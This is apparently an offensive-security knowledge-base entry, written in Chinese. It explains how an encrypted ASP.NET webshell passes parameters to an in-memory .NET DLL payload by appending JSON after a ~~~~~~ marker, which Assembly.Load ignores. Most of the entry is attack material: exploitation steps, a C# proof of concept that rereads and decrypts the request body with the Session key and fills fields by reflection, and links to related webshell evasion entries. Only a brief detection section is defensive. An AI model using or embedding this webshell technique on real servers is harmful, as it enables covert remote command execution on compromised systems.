---
id: web-dotnet-aspx-assembly-load-dll-tail-append-json-params
title: 给内存加载的 .NET DLL 传参：DLL 尾部 ~~~~~~ 标记后追加 JSON，Assembly.Load 忽略 COFF 尾随数据，Payload 用 Session key 二次解密请求体切出参数
type: scenario
domain: web
path: web/dotnet
technique: dotnet-assembly-load-dll-tail-append-json-params
tags:
- dotnet
- aspnet
- aspx
- webshell
- assembly-load
- coff
- parameter-passing
- json
- reflection
- encrypted-traffic
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:48:04+08:00'
  notes: 已对照原文与示意图核对：DLL 尾部追加参数后整段 AES 加密、Assembly.Load 忽略 COFF 尾随数据的说明一致；fillParams/getExtraData/IndexOf 代码与原文一致（6 字节 0x7e 标记、IndexOf count==2 返回第二次命中下标、JavaScriptSerializer 反序列化 Dictionary、GetField(k).SetValue(this,v) 反射写字段、Session key 二次解密请求体）。未实机复现。
url: /docs/web/dotnet/web-dotnet-aspx-assembly-load-dll-tail-append-json-params/
draft: false
kb_aliases:
- DLL 尾部追加参数
- Assembly.Load 忽略尾部数据
- COFF 尾随数据传参
- ~~~~~~ 标记切参数
- Payload 二次解密取参数
- 已编译 DLL 参数化
---

## 一句话结论

在服务端用 `Assembly.Load(byte[])` 内存加载已编译 .NET DLL（payload 在重写的 `Equals` 里执行）、而客户端（Java，跨平台）无法现场编译 C# 时，把参数以 JSON 追加到 DLL 文件尾部：DLL 末尾先放 6 字节 `0x7e` 标记（`~~~~~~`）再跟 JSON，整段 AES 加密后 POST。服务端解密后 `Assembly.Load` 解析 COFF 时会忽略尾随数据照常加载；Payload 的 `Equals` 被调到时，用 Session 里的 key 重新解密原请求体，按第二次命中的 `~~~~~~` 切出尾部 JSON → `JavaScriptSerializer` 反序列化成 Dictionary → 反射 `GetField(k).SetValue(this, v)` 写进 Payload 字段。

## 原理

- .NET `Assembly.Load(byte[])` 只按 COFF/PE 头与节表解析映像，文件尾附加的数据不影响加载（原文：“解析时会自动忽略 COFF 文件尾部附加的额外数据”）——“DLL + 尾巴参数”可以同段加载。
- 客户端是 Java 写的跨平台客户端，无法动态改 C# DLL，于是把参数拼在 DLL 后面一起 AES 加密。
- 服务端解密得到「DLL + 参数」直接 `Assembly.Load(...)` 不报错，随后 `CreateInstance("Payload").Equals(this)` 进入 Payload；Payload 可访问 Session 与 Request：`Request.InputStream.Seek(0,0); Request.BinaryRead(Request.ContentLength)` 重新取回原始密文，用 `Session[0]` 的 key 再解一次，拿回「DLL + 参数」明文。
- 定位参数：在解密后的字节中找 6 个 `0x7e` 的标记（`~~~~~~`），从其后取到末尾 → `Encoding.Default.GetString` → `JavaScriptSerializer().Deserialize<Dictionary<string,object>>`；遍历字典 `this.GetType().GetField(k).SetValue(this, v)` 填 Payload 字段。原文 `IndexOf` 对同一标记计数，`count==2` 时返回该次命中下标（第二次命中）——用二段定位切尾部。
- 该手法让「同一份预编译 DLL」可带不同运行参数复用，是 .NET 版加密一句话木马参数化的关键。

## 触发条件

- 服务端以 `Assembly.Load(byte[])` 内存加载已编译 .NET DLL，且 payload 可在被调用方法（如 `Equals(this)`）内执行；
- payload 能拿到 Request 与 Session（如 `Equals(this)` 传入 Page 对象），能重读请求体、取会话 key；
- 客户端不能动态编译 C# DLL，需把运行参数带给已编译 payload。

## 利用步骤

1. 客户端拼包：`dll_bytes + b"~~~~~~" + json`（JSON 如 `{"cmd":"whoami"}`），整段用会话 key AES 加密后 POST。
2. 服务端 `Assembly.Load(decryptContent)` 忽略尾部成功加载 → `CreateInstance("Payload").Equals(this)` 进入 Payload。
3. Payload 的 `fillParams()`：`Request.InputStream.Seek(0,0)` → `BinaryRead(ContentLength)` → 以 `Encoding.Default.GetBytes(Session[0]+"")` 为 key 做 Rijndael 解密 → `getExtraData` 找 6×0x7e 标记 → 取标记后字节 → `JavaScriptSerializer` 反序列化为 Dictionary → `GetField(k).SetValue(this, value)` 写入字段。
4. 之后 Payload 用这些字段执行命令/操作。

## PoC

```csharp
private void fillParams()
{
    this.Request.InputStream.Seek(0, 0);
    byte[] fullData = Request.BinaryRead(Request.ContentLength);
    byte[] key = System.Text.Encoding.Default.GetBytes(Session[0] + "");
    fullData = new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(key, key).TransformFinalBlock(fullData, 0, fullData.Length);
    Dictionary<string, object> extraMap = getExtraData(fullData);
    if (extraMap != null)
    {
        foreach (var f in extraMap)
        {
            this.GetType().GetField(f.Key).SetValue(this, f.Value);
        }
    }
}

private Dictionary<string, object> getExtraData(byte[] fullData)
{
    int extraIndex = IndexOf(fullData, new byte[] { 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e });
    byte[] extraData = new List<byte>(fullData).GetRange(extraIndex + 6, fullData.Length - extraIndex - 6).ToArray();
    String extraStr = System.Text.Encoding.Default.GetString(extraData);
    System.Web.Script.Serialization.JavaScriptSerializer serializer = new System.Web.Script.Serialization.JavaScriptSerializer();
    return serializer.Deserialize<Dictionary<string, object>>(extraStr);
}
// IndexOf 对 6 字节 0x7e 标记计数，count==2（第二次命中）时返回该下标
```

## 变体与关联

- [[web-dotnet-dynamic-session-key-aes-aspx-webshell-assembly-load]]（配套的 .NET 加密一句话木马：Session key 握手 + AES + Assembly.Load + Equals(this)）
- [[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]（同族 aspx 马的编译产物免杀）
- [[web-php-rce-encrypted-webshell-session-key-aes-variable-function]]（同系列 PHP 版用 `func|param` 文本传参，不需尾部追加）
- 边界：需 payload 能重读请求体（先 `Seek(0,0)`）；标记若在 DLL 中已出现一次则取第二次命中；尾部追加对强签名/加壳 DLL 可能影响校验；换 `Assembly.LoadFile/LoadFrom` 同样忽略尾部。

## 检测与防御

- 检测：ASPX/ASHX 里 `Request.BinaryRead` + `Assembly.Load` 组合；请求体是大段高熵密文（解密后是 PE 头 `MZ` + 尾部 JSON）。
- RASP/ETW 监控 `Assembly.Load`；上传目录禁止脚本执行；流量侧对握手式会话 + 高熵 POST 告警。
- 防御：禁止页面从请求流直接 `Assembly.Load`；站点最小权限运行。
